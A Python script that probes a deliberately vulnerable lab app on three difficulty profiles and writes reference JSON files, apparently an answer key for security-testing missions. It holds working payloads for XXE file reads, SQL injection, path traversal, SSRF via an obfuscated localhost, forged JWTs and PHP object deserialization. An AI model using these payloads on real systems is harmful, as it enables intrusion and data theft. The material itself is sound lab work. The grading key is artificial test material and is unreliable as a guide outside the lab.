#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""probe_lab.py — проверка /vulnlab/ на трёх профилях и сборка эталона.

Для каждого профиля (easy/medium/hard) выполняется ровно одна команда на
модуль. Признак уязвимости — строка VULNLAB_HIT:<модуль> в ответе. Из живого
поведения строится /root/missions/vulnlab_<профиль>.json: список уязвимых
модулей с severity/CWE и список закрытых (отрицательные контроли).

    python3 probe_lab.py [easy|medium|hard|all]
"""
import base64
import json
import os
import re
import subprocess
import sys

B = os.environ.get("LAB_BASE", "http://194.247.183.45:8081")
C = "intelligent_ardinghelli"
OUT = "/root/missions"
CURL = "/usr/bin/curl"

META = {
    "idor": ("medium", "CWE-639", 6.5,
             "IDOR: заметка другого пользователя по id"),
    "redir": ("medium", "CWE-601", 4.3,
              "Open redirect через параметр next"),
    "trav": ("high", "CWE-22", 7.5,
             "Path traversal при чтении файла"),
    "xxe": ("high", "CWE-611", 8.2,
            "XXE с чтением локального файла"),
    "order": ("high", "CWE-89", 8.8,
              "SQL-инъекция в ORDER BY"),
    "ssrf": ("high", "CWE-918", 7.5,
             "SSRF: сервер загружает внутренний адрес"),
    "jwt": ("critical", "CWE-347", 9.1,
            "JWT alg=none принимается как admin"),
    "blind": ("high", "CWE-89", 8.6,
              "Слепая SQL-инъекция по логическому признаку"),
    "deser": ("high", "CWE-502", 8.8,
              "Небезопасная десериализация PHP-объекта"),
}


def b64u(raw):
    return base64.urlsafe_b64encode(raw.encode()).rstrip(b"=").decode()


def jwt_none():
    return "%s.%s." % (b64u('{"alg":"none","typ":"JWT"}'),
                       b64u('{"role":"admin","sub":"guest"}'))


def jwt_hs256(secret="secret"):
    import hashlib
    import hmac
    h = b64u('{"alg":"HS256","typ":"JWT"}')
    p = b64u('{"role":"admin","sub":"guest"}')
    sig = hmac.new(secret.encode(), (h + "." + p).encode(), hashlib.sha256).digest()
    return "%s.%s.%s" % (h, p, base64.urlsafe_b64encode(sig).rstrip(b"=").decode())


def deser_payload():
    inner = ('O:4:"Note":2:{s:4:"path";s:%d:"/opt/vulnlab/writable/pwn.txt";'
             's:7:"content";s:5:"hello";}')
    s = inner % len("/opt/vulnlab/writable/pwn.txt")
    return base64.b64encode(s.encode()).decode()


def xxe_payload():
    return ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM '
            '"file:///opt/vulnlab/flags/xxe.txt">]><r>&x;</r>')


# модуль -> (путь, аргументы curl)
HARD_CMDS = {
    "idor": ["-b", "uid=3", "%s/vulnlab/idor.php?id=1" % B],
    "blind": ["%s/vulnlab/blind.php?id=1/**/%%26%%26/**/1=1" % B],
    "jwt": ["%s/vulnlab/jwt.php?token=%s" % (B, jwt_hs256())],
}


def cmds(profile):
    base = {
        "idor": ["%s/vulnlab/idor.php?id=3" % B],
        "redir": ["-i", "%s/vulnlab/redir.php?next=http://evil.example/" % B],
        "trav": ["%s/vulnlab/trav.php?file=/opt/vulnlab/flag.txt" % B],
        "xxe": ["--data-urlencode", "xml=" + xxe_payload(),
                "%s/vulnlab/xxe.php" % B],
        "order": ["%s/vulnlab/order.php?sort=id%%27&debug=1" % B],
        "ssrf": ["-i", "%s/vulnlab/ssrf.php?url=http://%s"
                       "/vulnlab/internal.php" % (B, SSRF_HOST[profile])],
        "jwt": ["%s/vulnlab/jwt.php?token=%s" % (B, jwt_none())],
        "blind": ["%s/vulnlab/blind.php?id=1%%20AND%%201=1" % B],
        "deser": ["%s/vulnlab/deser.php?data=%s" % (B, deser_payload())],
    }
    if profile == "hard":
        base.update(HARD_CMDS)
    return base


# Внутри контейнера сервис слушает 80, снаружи это 8081.
SSRF_HOST = {"easy": "127.0.0.1", "medium": "localhost",
             "hard": "0x7f000001"}
HARD_ALT = {}


def run(args):
    p = subprocess.run([CURL, "-s"] + args, capture_output=True, text=True,
                       timeout=30)
    return (p.stdout or "") + (p.stderr or "")


def set_profile(name):
    subprocess.run(["docker", "exec", C, "sh", "-c",
                    "echo %s > /opt/vulnlab/profile.txt" % name],
                   check=False, capture_output=True, text=True)


def probe(profile):
    set_profile(profile)
    out = {}
    for mod, args in cmds(profile).items():
        body = run(args)
        hit = ("VULNLAB_HIT:%s" % mod) in body
        if not hit and profile == "hard" and mod in HARD_ALT:
            body = run(HARD_ALT[mod])
            hit = ("VULNLAB_HIT:%s" % mod) in body
            if hit:
                out[mod + "_alt"] = "decimal IP 2130706433"
        out[mod] = {"vulnerable": hit,
                    "evidence": re.sub(r"\s+", " ", body)[:160]}
    return out


def main():
    which = sys.argv[1] if len(sys.argv) > 1 else "all"
    profiles = ["easy", "medium", "hard"] if which == "all" else [which]
    summary = {}
    for prof in profiles:
        res = probe(prof)
        findings, closed = [], []
        for mod, data in res.items():
            base = mod.replace("_alt", "")
            if base not in META or "_alt" in mod:
                continue
            sev, cwe, cvss, title = META[base]
            if data["vulnerable"]:
                findings.append({
                    "id": base, "title": title, "severity": sev, "cwe": cwe,
                    "cvss": cvss, "endpoint": "/vulnlab/%s.php" % base,
                    "note": data["evidence"][:120],
                })
            else:
                closed.append({"id": base, "endpoint": "/vulnlab/%s.php" % base,
                               "why": data["evidence"][:100]})
        doc = {"target": B, "level": prof, "suite": "vulnlab",
               "checked_at": subprocess.run(["date", "-u"], capture_output=True,
                                            text=True).stdout.strip(),
               "findings": findings, "closed": closed,
               "modules": [m for m in META]}
        path = os.path.join(OUT, "vulnlab_%s.json" % prof)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(doc, f, ensure_ascii=False, indent=2)
        summary[prof] = {"vulnerable": [f["id"] for f in findings],
                         "closed": [c["id"] for c in closed],
                         "file": path}
        print(json.dumps(summary[prof], ensure_ascii=False))
    set_profile("easy")
    print(json.dumps(summary, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main())
